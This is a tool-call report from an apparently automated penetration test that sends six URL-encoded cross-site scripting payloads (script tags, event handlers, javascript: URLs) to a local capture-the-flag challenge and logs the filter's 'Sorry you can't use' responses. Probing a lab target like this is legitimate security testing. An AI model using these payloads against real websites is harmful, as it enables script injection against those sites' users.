# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: batch_xss_tag_filter_probe
- **Call ID**: 3Icj2ABtNNVcor3oXw9tXhXwmBO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32778
concurrent: 3
delay-seconds: 0.5
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E
    /page?name=%3Cimg%20src=x%20onerror=alert('XSS')%3E
    /page?name=%3Csvg%20onload=alert('XSS')%3E
    /page?name=%3Ca%20href%3D%22javascript%3Aalert('XSS')%22%3Eclick%3C/a%3E
    /page?name=%3Ciframe%20src%3D%22javascript%3Aalert('XSS')%22%3E%3C/iframe%3E
    /page?name=%3Cinput%20onfocus=alert('XSS')%20autofocus%3E
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 3, Delay: 0.50s, Timeout: 10s
[info] Delay specified, forcing sequential execution (concurrent=1)
[info] Starting sequential batch requests...
[info] [1/6] /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E -> Status: 200, Size: 811 bytes
[info] [2/6] /page?name=%3Cimg%20src=x%20onerror=alert('XSS')%3E -> Status: 200, Size: 812 bytes
[info] [3/6] /page?name=%3Csvg%20onload=alert('XSS')%3E -> Status: 200, Size: 811 bytes
[info] [4/6] /page?name=%3Ca%20href%3D%22javascript%3Aalert('XSS')%22%3Eclick%3C/a%3E -> Status: 200, Size: 811 bytes
[info] [5/6] /page?name=%3Ciframe%20src%3D%22javascript%3Aalert('XSS')%22%3E%3C/iframe%3E -> Status: 200, Size: 811 bytes
[info] [6/6] /page?name=%3Cinput%20onfocus=alert('XSS')%20autofocus%3E -> Status: 200, Size: 806 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3358309624.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:15:40 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cimg%20src=x%20onerror=alert('XSS')%3E
Status: 200
Size: 812 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:15:41 GMT
Content-Length: 812


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onerror'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Csvg%20onload=alert('XSS')%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:15:41 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Ca%20href%3D%22javascript%3Aalert('XSS')%22%3Eclick%3C/a%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:15:42 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Ciframe%20src%3D%22javascript%3Aalert('XSS')%22%3E%3C/iframe%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:15:42 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%3Cinput%20onfocus=alert('XSS')%20autofocus%3E
Status: 200
Size: 806 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:15:43 GMT
Content-Length: 806


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E   200      811       
[info] 2      /page?name=%3Cimg%20src=x%20onerror=alert('XS...   200      812       
[info] 3      /page?name=%3Csvg%20onload=alert('XSS')%3E         200      811       
[info] 4      /page?name=%3Ca%20href%3D%22javascript%3Aaler...   200      811       
[info] 5      /page?name=%3Ciframe%20src%3D%22javascript%3A...   200      811       
[info] 6      /page?name=%3Cinput%20onfocus=alert('XSS')%20...   200      806       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
